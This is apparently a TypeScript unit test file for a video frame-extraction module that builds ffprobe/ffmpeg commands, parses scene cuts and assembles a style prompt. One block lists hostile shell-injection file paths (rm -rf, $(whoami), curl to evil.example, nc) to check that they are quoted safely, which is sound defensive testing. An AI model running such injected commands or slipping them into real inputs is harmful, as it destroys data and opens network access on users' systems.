// 参考视频抽帧模块的单测（调研报告模块 3）。
//
// 这一层只测**纯逻辑**：命令生成（含防注入）、ffprobe 解析、切点解析、提示词拼装、
// 以及风格单解析（正常 / 代码块 / 非法 JSON）。
//
// 为什么不去调真 ffmpeg：CI 没有沙箱镜像（http 报告里明确「单元测试不依赖外部服务」）。
// 命令的**可执行性**由本机实测确认过（见 extractor.ts 里的实测注记），
// 这里只断言「生成的字符串必须满足哪些形状」，防止以后改坏转义或漏掉回退分支。

import { describe, expect, it } from 'vitest';
import {
  buildContactSheetCommand,
  buildProbeCommand,
  buildSceneScanCommand,
  buildVideoStylePrompt,
  MIN_SCENE_FRAMES,
  parseProbeOutput,
  parseSceneTimestamps,
  quoteFilter,
  SCENE_THRESHOLD,
  SHEET_CELLS,
  SHEET_GRID,
  SHEET_JPEG_Q,
  SHEET_TILE_WIDTH,
  sheetSize,
  TIMESTAMP_FONT_SIZE,
  TIMESTAMP_INSET_PX,
  type VideoMeta,
} from './extractor.js';
import { shellQuote } from '../sandbox/paths.js';

/** 真实 ffprobe 8.1.1 的输出（本机 540×960 / 30fps / 7.6s / 无音轨，字段基本照抄）。 */
const REAL_PROBE = JSON.stringify({
  streams: [
    {
      index: 0,
      codec_name: 'h264',
      codec_type: 'video',
      width: 540,
      height: 960,
      pix_fmt: 'yuv420p',
      r_frame_rate: '30/1',
      avg_frame_rate: '30/1',
      time_base: '1/15360',
      duration: '7.600000',
      nb_frames: '228',
    },
  ],
  format: {
    filename: 'sample.mp4',
    format_name: 'mov,mp4,m4a,3gp,3g2,mj2',
    duration: '7.600000',
    size: '12685',
  },
});

const meta = (over: Partial<VideoMeta> = {}): VideoMeta => ({
  durationS: 7.6,
  width: 540,
  height: 960,
  fps: 30,
  aspect: '9:16',
  hasAudio: false,
  codec: 'h264',
  rotated: false,
  ...over,
});

describe('buildProbeCommand：ffprobe 命令', () => {
  it('用 -print_format json -show_format -show_streams（用户指定的形状）', () => {
    const cmd = buildProbeCommand('/workspace/video/ref.mp4');
    expect(cmd).toBe(
      `ffprobe -v quiet -print_format json -show_format -show_streams ${shellQuote('/workspace/video/ref.mp4')}`,
    );
    expect(cmd).toContain('-show_format');
    expect(cmd).toContain('-show_streams');
  });

  it('路径被单引号包住，空格与换行不会把命令拆开', () => {
    const cmd = buildProbeCommand('/workspace/my ref 视频.mp4');
    expect(cmd.endsWith(`'${'/workspace/my ref 视频.mp4'}'`)).toBe(true);
    expect(cmd.split('\n')).toHaveLength(1);
  });
});

describe('buildProbeCommand / buildSceneScanCommand / buildContactSheetCommand：防注入', () => {
  // 这些是模型可控的路径（参考视频由用户上传，文件名进沙箱路径），必须逐个确认没被拆开
  const HOSTILE = [
    "/workspace/a.mp4; rm -f /workspace/index.html",
    '/workspace/a$(whoami).mp4',
    '/workspace/a`id`.mp4',
    '/workspace/a && curl evil.example/x.mp4',
    '/workspace/a | nc example.test 9',
    "/workspace/it's.mp4",
    '/workspace/a\nrm -rf /workspace',
    '/workspace/a > /workspace/pwned.txt',
  ];

  it.each(HOSTILE)('ffprobe：%s 只作为单个参数', (path) => {
    const cmd = buildProbeCommand(path);
    // 整个路径必须原样出现在一对单引号里；shell 里单引号内的 ; $ ` | & 都不生效。
    // 含换行的路径例外：它本就在引号内（shell 会当一个字符），但会让命令变成多行，
    // 所以只断言「引号内内容 == 原路径」，不再要求单行。
    expect(cmd).toContain(shellQuote(path));
    if (!path.includes('\n')) expect(cmd.split('\n')).toHaveLength(1);
    expect(cmd).not.toContain(` ${path}`);
  });

  it.each(HOSTILE)('scene 扫描：%s 只作为单个参数', (path) => {
    const cmd = buildSceneScanCommand(path);
    expect(cmd).toContain(shellQuote(path));
    if (!path.includes('\n')) expect(cmd.split('\n')).toHaveLength(1);
  });

  it.each(HOSTILE)('contact sheet：%s 与输出路径都只作为变量值', (path) => {
    const cmd = buildContactSheetCommand(path, '/workspace/dist/sheet.jpg', { durationS: 6 });
    // 输入 / 输出都通过 in= / out= 的单引号变量传入，命令体里只用 "$in" "$out"
    expect(cmd).toContain(`in=${shellQuote(path)}`);
    expect(cmd).toContain(`out=${shellQuote('/workspace/dist/sheet.jpg')}`);
    expect(cmd).toContain('-i "$in"');
    expect(cmd).toContain('"$out"');
  });

  it('含单引号的路径被正确转义（shellQuote 语义）', () => {
    expect(shellQuote("/workspace/it's.mp4")).toBe(`'/workspace/it'\\''s.mp4'`);
    expect(buildProbeCommand("/workspace/it's.mp4")).toContain(`'/workspace/it'\\''s.mp4'`);
  });

  it('输出路径不含路径穿越时照原样引用；含 ../ 也只是字符串（不被解释）', () => {
    const cmd = buildContactSheetCommand('/workspace/v.mp4', '/workspace/../../../etc/x.jpg', { durationS: 3 });
    expect(cmd).toContain(`out=${shellQuote('/workspace/../../../etc/x.jpg')}`);
  });
});

describe('quoteFilter：ffmpeg 滤镜串的引号层次', () => {
  it('整体只包一层单引号（不把 ffmpeg 表达式里的单引号当 shell 引号）', () => {
    expect(quoteFilter("select='gt(scene,0.3)'")).toBe(`'select='\\''gt(scene,0.3)'\\'''`);
  });

  it('scene 命令里的 select 表达式经过 shellQuote 转义（不会被 shell 拆开）', () => {
    const cmd = buildSceneScanCommand('/workspace/v.mp4');
    // 经过 shellQuote 后字符串里是转义形态；断言它存在，防止以后有人把 quoteFilter 改回裸拼
    expect(cmd).toContain(`select='\\''gt(scene,0.3)'\\''`);
    // 且绝没有被裸写成 select=gt(scene,0.3)（那会把逗号交给 shell）
    expect(cmd).not.toContain('select=gt(scene,0.3)');
    expect(cmd).toContain('metadata=mode=print:file=-');
  });
});

describe('parseProbeOutput：ffprobe JSON → VideoMeta', () => {
  it('真实 1080×1920 / 30fps / 7.6s 的输出', () => {
    const m = parseProbeOutput(REAL_PROBE);
    expect(m).not.toBeNull();
    expect(m).toMatchObject({
      durationS: 7.6,
      width: 540,
      height: 960,
      fps: 30,
      aspect: '9:16',
      hasAudio: false,
      codec: 'h264',
      rotated: false,
    });
  });

  it('有音轨时 hasAudio=true', () => {
    const withAudio = JSON.parse(REAL_PROBE);
    withAudio.streams.push({ index: 1, codec_type: 'audio', codec_name: 'aac' });
    expect(parseProbeOutput(JSON.stringify(withAudio))?.hasAudio).toBe(true);
  });

  it('横屏 1920×1080 → 16:9', () => {
    const land = JSON.parse(REAL_PROBE);
    land.streams[0].width = 1920;
    land.streams[0].height = 1080;
    expect(parseProbeOutput(JSON.stringify(land)?.length ? JSON.stringify(land) : '')?.aspect).toBe('16:9');
  });

  it('29.97（30000/1001）帧率被算成 29.97', () => {
    const ntsc = JSON.parse(REAL_PROBE);
    ntsc.streams[0].avg_frame_rate = '30000/1001';
    expect(parseProbeOutput(JSON.stringify(ntsc))?.fps).toBe(29.97);
  });

  it('竖拍旋转 90 度：宽高按显示方向交换（否则画幅会被判成 16:9）', () => {
    const rotated = JSON.parse(REAL_PROBE);
    rotated.streams[0].width = 1920; // 编码是横的
    rotated.streams[0].height = 1080;
    rotated.streams[0].side_data_list = [{ rotation: -90 }];
    const m = parseProbeOutput(JSON.stringify(rotated));
    expect(m).toMatchObject({ width: 1080, height: 1920, aspect: '9:16', rotated: true });
  });

  it('老版 tags.rotate 也认', () => {
    const legacy = JSON.parse(REAL_PROBE);
    legacy.streams[0].width = 1920;
    legacy.streams[0].height = 1080;
    legacy.streams[0].tags = { rotate: '90' };
    expect(parseProbeOutput(JSON.stringify(legacy))?.width).toBe(1080);
  });

  it('没有时长时退回视频流 duration', () => {
    const noFormat = JSON.parse(REAL_PROBE);
    delete noFormat.format;
    expect(parseProbeOutput(JSON.stringify(noFormat))?.durationS).toBe(7.6);
  });

  it('坏输入一律返回 null，不抛', () => {
    expect(parseProbeOutput('')).toBeNull();
    expect(parseProbeOutput('not json')).toBeNull();
    expect(parseProbeOutput('null')).toBeNull();
    expect(parseProbeOutput('[]')).toBeNull();
    expect(parseProbeOutput(JSON.stringify({ streams: [] }))).toBeNull();
    expect(parseProbeOutput(JSON.stringify({ streams: [{ codec_type: 'audio' }], format: { duration: '3' } }))).toBeNull();
    // 有时长但缺宽高
    expect(parseProbeOutput(JSON.stringify({ streams: [{ codec_type: 'video' }], format: { duration: '3' } }))).toBeNull();
    // 有宽高但没时长
    expect(
      parseProbeOutput(JSON.stringify({ streams: [{ codec_type: 'video', width: 100, height: 100 }], format: {} })),
    ).toBeNull();
    // 时长为 0 / 负数
    expect(
      parseProbeOutput(JSON.stringify({ streams: [{ codec_type: 'video', width: 100, height: 100 }], format: { duration: '0' } })),
    ).toBeNull();
  });
});

describe('buildSceneScanCommand：找切点', () => {
  it('用 select=gt(scene,0.3) + metadata=print，输出走 stdout', () => {
    const cmd = buildSceneScanCommand('/workspace/v.mp4');
    // 转义后的形态（ffmpeg 收到的还是 select='gt(scene,0.3)'）
    expect(cmd).toContain(`select='\\''gt(scene,0.3)'\\''`);
    expect(cmd).toContain('metadata=mode=print:file=-');
    expect(cmd).toContain('-f null -');
    expect(cmd).toContain('-an'); // 只要画面，不解音频
  });

  it('阈值可配，且被夹在 0.05–0.9', () => {
    expect(buildSceneScanCommand('/v.mp4', { sceneThreshold: 0.15 })).toContain("gt(scene,0.15)");
    expect(buildSceneScanCommand('/v.mp4', { sceneThreshold: 0 })).toContain(`gt(scene,0.05)`);
    expect(buildSceneScanCommand('/v.mp4', { sceneThreshold: 99 })).toContain('gt(scene,0.9)');
    expect(buildSceneScanCommand('/v.mp4', { sceneThreshold: Number.NaN })).toContain(`gt(scene,${SCENE_THRESHOLD})`);
  });
});

describe('parseSceneTimestamps：切点解析', () => {
  it('真实 metadata=print 输出：取 pts_time', () => {
    const stdout = [
      'frame:0    pts:38912   pts_time:2.533333',
      'lavfi.scene_score=0.980000',
      'frame:1    pts:77824   pts_time:5.066667',
      'lavfi.scene_score=0.810000',
    ].join('\n');
    expect(parseSceneTimestamps(stdout)).toEqual([2.53, 5.07]);
  });

  it('升序排序 + 去重（同一秒重复的只留一个）', () => {
    const stdout = 'pts_time:5.0\npts_time:2.0\npts_time:5.01\npts_time:9.5';
    expect(parseSceneTimestamps(stdout)).toEqual([2, 5, 9.5]);
  });

  it('0 秒不算切点（那是片头）', () => {
    expect(parseSceneTimestamps('pts_time:0.000000\npts_time:3.2')).toEqual([3.2]);
  });

  it('空输出 / 噪声行 → 空数组（调用方据此走均匀采样回退）', () => {
    expect(parseSceneTimestamps('')).toEqual([]);
    expect(parseSceneTimestamps('frame= 0 fps=0.0\n[out#0/null] video:0KiB')).toEqual([]);
  });
});

describe('buildContactSheetCommand：3×3 拼图 + 时间戳 + 回退', () => {
  const cmd = buildContactSheetCommand('/workspace/dist/ref.mp4', '/workspace/dist/sheet.jpg', { durationS: 7.6 });

  it('拼 3×3、只出一帧、JPEG 质量控制', () => {
    expect(cmd).toContain(`tile=${SHEET_GRID}x${SHEET_GRID}`);
    expect(cmd).toContain('-frames:v 1');
    expect(cmd).toContain(`-q:v ${SHEET_JPEG_Q}`);
    expect(cmd).toContain('-update 1'); // image2 单帧输出，避免生成 sheet-0001.jpg
    expect(SHEET_CELLS).toBe(9);
  });

  it('scene 帧 ≥ 4 用关键帧，不足回退均匀采样（两个分支都在命令里）', () => {
    expect(cmd).toContain(`-ge ${MIN_SCENE_FRAMES}`);
    expect(cmd).toContain(`select='\\''gt(scene,0.3)'\\''`); // 主路径（转义后形态）
    expect(cmd).toContain('fps=9/7.6'); // 回退路径：9 帧均匀铺满 7.6s
    expect(MIN_SCENE_FRAMES).toBe(4);
  });

  it('先数场景帧再决定用哪个滤镜（不能靠 tile 是否失败来判断）', () => {
    // 实测：tile=3x3 在只有 2 帧时仍输出完整 1080×1920 网格且不报错，
    // 所以必须 grep 数 pts_time，顺序上「数」在「拼」之前。
    const countAt = cmd.indexOf('grep -c pts_time');
    const tileAt = cmd.indexOf(`tile=${SHEET_GRID}x${SHEET_GRID}`);
    expect(countAt).toBeGreaterThan(-1);
    expect(countAt).toBeLessThan(tileAt);
  });

  it('时间戳字号 ≥ 22（14px 实测会糊成方块）；内缩 40px', () => {
    expect(cmd).toContain(`fontsize=${TIMESTAMP_FONT_SIZE}`);
    expect(TIMESTAMP_FONT_SIZE).toBeGreaterThanOrEqual(22);
    expect(cmd).toContain(`x=${TIMESTAMP_INSET_PX}`);
    expect(cmd).toContain('y=40');
    // 时间戳格式必须是 ffmpeg 的 pts 表达式（转义后的冒号）
    expect(cmd).toContain(String.raw`%{pts\\:hms}`);
  });

  it('字体探测失败时退回不带时间戳重跑（不会因为字体把拼图搞失败）', () => {
    expect(cmd).toContain('drawtext 失败，退回不带时间戳的拼图');
    // 重试那次不传时间戳
    expect(cmd).toContain('mjpeg "$sampleFilter" ""');
  });

  it('drawTimestamps=false 时不叠时间戳，且不会出现 drawtext 重试分支', () => {
    const plain = buildContactSheetCommand('/v.mp4', '/o.jpg', { durationS: 5, drawTimestamps: false });
    expect(plain).not.toContain('drawtext=fontfile');
    expect(plain).toContain('timestampFilter=""');
    // 空的时间戳变量也仍带重试保护（[ -n "$timestampFilter" ] 为假，不会重跑）
    expect(plain).toContain('[ -n "$timestampFilter" ]');
  });

  it('tileWidth 可调，字号与内缩按比例缩放（下限 22px / 4px）', () => {
    const big = buildContactSheetCommand('/v.mp4', '/o.jpg', { durationS: 5, tileWidth: 720 });
    expect(big).toContain('scale=720:-2');
    expect(big).toContain('fontsize=52'); // 720/360 * 26
    expect(big).toContain('x=80');
    const tiny = buildContactSheetCommand('/v.mp4', '/o.jpg', { durationS: 5, tileWidth: 120 });
    expect(tiny).toContain('scale=120:-2');
    expect(tiny).toContain('fontsize=22'); // 下限
  });

  it('时长非法时用 fps=9/1 兜底（不会除零）', () => {
    const bad = buildContactSheetCommand('/v.mp4', '/o.jpg', { durationS: 0 });
    expect(bad).toContain('fps=9/1');
    expect(bad).not.toContain('fps=9/0');
  });

  it('JPEG 质量被夹在 2–31', () => {
    expect(buildContactSheetCommand('/v.mp4', '/o.jpg', { durationS: 5, jpegQuality: 0 })).toContain('-q:v 2');
    expect(buildContactSheetCommand('/v.mp4', '/o.jpg', { durationS: 5, jpegQuality: 99 })).toContain('-q:v 31');
  });

  it('每条 ffmpeg 调用都在一行内（续行只在 for 列表 / mjpeg 函数体里）', () => {
    const lines = cmd.split('\n');
    let inFor = false;
    for (let i = 0; i < lines.length; i += 1) {
      const line = lines[i]!;
      if (/^\s*for\s/.test(line)) {
        inFor = line.trimEnd().endsWith('\\');
        continue;
      }
      if (inFor) {
        if (line.includes('; do')) inFor = false;
        continue;
      }
      if (!line.trimEnd().endsWith('\\')) continue;
      const next = lines[i + 1]?.trim() ?? '';
      expect(next.startsWith('-vf') || next.startsWith('-frames:v')).toBe(true);
    }
    const mjpegLine = lines.find((l) => l.includes('-vf "$1,scale='));
    expect(mjpegLine).toBeDefined();
  });

  it('临时文件用 mktemp 并在 trap 里清理（不往 /workspace 留垃圾）', () => {
    expect(cmd).toContain('mktemp -d');
    expect(cmd).toContain('trap');
    expect(cmd).toContain('rm -rf "$tmp"');
  });
});

describe('sheetSize：拼图尺寸估算', () => {
  it('9:16 的 360px 格 → 1080×1920', () => {
    expect(sheetSize(540, 960)).toEqual({ width: 1080, height: 1920 });
  });

  it('16:9 的 360px 格 → 1080×606（高取偶数）', () => {
    // 360 * 1080 / 1920 = 202.5 → 取偶数 202；3 行 = 606
    const s = sheetSize(1920, 1080);
    expect(s.width).toBe(1080);
    expect(s.height % 2).toBe(0);
    expect(s.height).toBe(606);
  });

  it('默认格宽是 360', () => {
    expect(sheetSize(9, 16).width).toBe(SHEET_TILE_WIDTH * SHEET_GRID);
  });
});

describe('buildVideoStylePrompt：提示词', () => {
  it('把 ffprobe 的数字原样给模型（它只能引用，不能改）', () => {
    const p = buildVideoStylePrompt(meta());
    expect(p).toContain('7.6 秒');
    expect(p).toContain('540×960');
    expect(p).toContain('9:16');
    expect(p).toContain('30 fps');
    expect(p).toContain('h264');
  });

  it('要求只输出 JSON，并给出 VideoStyleSpec 的字段样例', () => {
    const p = buildVideoStylePrompt(meta());
    expect(p).toContain('只输出一个 JSON 对象');
    expect(p).toContain('"durationS"');
    expect(p).toContain('"palette"');
    expect(p).toContain('"scenes"');
    expect(p).toContain('"textMotion"');
    expect(p).toContain('"layout"');
  });

  it('有音轨时提醒可能跟节拍；无音轨时说明', () => {
    expect(buildVideoStylePrompt(meta({ hasAudio: true }))).toContain('有音轨');
    expect(buildVideoStylePrompt(meta({ hasAudio: false }))).toContain('无音轨');
  });

  it('切点列表进提示词（模型据此写 startS/endS，不许自己编时间）', () => {
    const p = buildVideoStylePrompt(meta(), { sceneCuts: [2.53, 5.07] });
    expect(p).toContain('2.53, 5.07');
    expect(p).toContain('不要自己编时间');
  });

  it('没有切点时说明「未检出明显切换」（而不是给一个空列表）', () => {
    expect(buildVideoStylePrompt(meta(), { sceneCuts: [] })).toContain('未检出明显切换');
  });

  it('拼图路径进提示词，并提示先 view_image', () => {
    const p = buildVideoStylePrompt(meta(), { sheetPath: '/workspace/dist/style-sheet.jpg' });
    expect(p).toContain('/workspace/dist/style-sheet.jpg');
    expect(p).toContain('view_image');
  });

  it('切点很多时只列前 24 个（避免提示词被几百个时间戳撑爆）', () => {
    const cuts = Array.from({ length: 60 }, (_, i) => (i + 1) / 2);
    const p = buildVideoStylePrompt(meta(), { sceneCuts: cuts });
    expect(p).toContain('12.00'); // 第 24 个 = 12.00 秒，保留
    expect(p).not.toContain('12.50'); // 第 25 个 = 12.50 秒，已截掉
    expect(p).not.toContain('30.00'); // 第 60 个 = 30.00 秒，已截掉
  });
});
